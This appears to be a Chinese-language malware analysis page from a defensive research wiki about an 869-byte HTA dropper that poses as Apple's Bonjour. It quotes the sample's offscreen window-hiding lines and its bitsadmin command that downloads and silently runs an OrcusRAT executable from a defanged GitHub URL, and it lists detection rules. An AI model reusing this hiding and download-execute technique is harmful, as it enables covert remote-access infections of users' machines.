---
type: sample-analysis
title: "Windows 2026-03 OrcusRAT（首次入库远控家族）伪装 Bonjour 的 869 字节离屏隐身 HTA（Window.MoveTo -4000,-4000 + bitsadmin 直拉 GitHub 载荷实样）"
track: "高危权限诱导"
platform: "Windows"
family: "OrcusRAT-Bitsadmin-HTA"
sha256: "b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc"
sample_date: "2026-03-23"
source_pool: "live_malwarebazaar"
sample_on_disk: true
local_sample_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/unpacked/b4580444411800ce/b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc.hta"
local_archive_path: "C:/my_huawei/端安全检测智能体/诱骗类调研wiki/corpus/samples/raw/b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc.zip"
parent_page: "[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控.md"
attack_surface: ["Windows-HTA-MSHTA-Execution", "Windows-LOLBin-Bitsadmin"]
coercion_mechanisms: ["forged-apple-bonjour-hta-hidden-execution"]
evasion_techniques: ["window-moveto-minus4000-offscreen-cloaking", "bitsadmin-transfer-github-raw-exe-fetch"]
solvable_layers: ["SG", "HSDR", "3B-Agent"]
---

# Windows 2026-03 OrcusRAT（首次入库远控家族）伪装 Bonjour 的 869 字节离屏隐身 HTA（Window.MoveTo -4000,-4000 + bitsadmin 直拉 GitHub 载荷实样）

> 归属主线：`高危权限诱导` | 平台：`Windows` | 家族：`OrcusRAT-Bitsadmin-HTA` | 关联事件页：[[[APT] MuddyWater 劫持机构邮箱诱装Atera-SimpleHelp合法RMM远控]]

## 1. 样本基础档案与本地落盘索引

| 字段 | 取值 |
| --- | --- |
| **SHA-256（解压后实样）** | `b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc` |
| **归档 SHA-256（MalwareBazaar）** | `b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc` |
| **原始样本名 / 格式 / 体积** | `1093d8a22a7de0ebe6c792af8402689b.hta` / `hta` / `869` bytes |
| **捕获时间 / 家族标签** | `2026-03-23` / `OrcusRAT` |
| **本地解压样本路径（永久留存）** | [b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc.hta](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/unpacked/b4580444411800ce/b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc.hta) |
| **本地原始加密归档（永久留存）** | [b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc.zip](file:///C:/my_huawei/%E7%AB%AF%E5%AE%89%E5%85%A8%E6%A3%80%E6%B5%8B%E6%99%BA%E8%83%BD%E4%BD%93/%E8%AF%B1%E9%AA%97%E7%B1%BB%E8%B0%83%E7%A0%94wiki/corpus/samples/raw/b4580444411800cef98b30d7fb599bbf69b230ccba2077710c4048f30b6acbcc.zip) |

## 2. 核心逆向发现与攻击手法剖析

2026-03-23 捕获的 **全库首例商业远控 `OrcusRAT` 极简 869 字节武器化 HTA 实样**。样本将应用名称伪造为苹果局域网服务 `<hta:application applicationname="Bonjour">`，启动瞬间执行 `Window.ReSizeTo 0, 0` 与 **`Window.MoveTo -4000, -4000`** 将窗口瞬间挪出可见桌面坐标之外，随即借 Windows 原生后台传输工具 **`bitsadmin /transfer 8 hxxps://github[.]com/om1cr0n-team/Lizardium/raw/refs/heads/main/tr[.]exe`** 依托合法 GitHub 域名拉取落地并静默启动 `OrcusRAT`！

### 实测字节级取证证据
- 离屏隐身 + `bitsadmin` 拉取 GitHub 完整铁证：`Window.ReSizeTo 0, 0; Window.MoveTo -4000, -4000`、`oShell.Run 'bitsadmin /transfer 8 hxxps://github[.]com/om1cr0n-team/Lizardium/raw/refs/heads/main/tr[.]exe ' & Str, DontShowWindow, WaitUntilFinished`。

## 3. 端到端诱骗与执行链条

经钓鱼附件或 URL 调用 `mshta.exe` 打开 869 字节 HTA -> 零尺寸移出屏幕 `-4000,-4000` 隐身 -> 借 `bitsadmin` 从 GitHub 下载 `tr.exe` 并自动执行植入 `OrcusRAT`。

## 4. 端安全检测智能体分层检出映射（SG / HSDR / page-tagger / 3B-Agent）

- **可覆盖检测层**：`SG, HSDR, 3B-Agent`
- **分层检出与防御落地**：`SG` 针对 `.hta` 含 `Window.MoveTo -` 负坐标隐身 + `bitsadmin /transfer` 下载 `.exe` 100% 静态判黑；`HSDR` 阻断 `mshta.exe` 派生 `bitsadmin.exe` 拉取可执行体并运行。
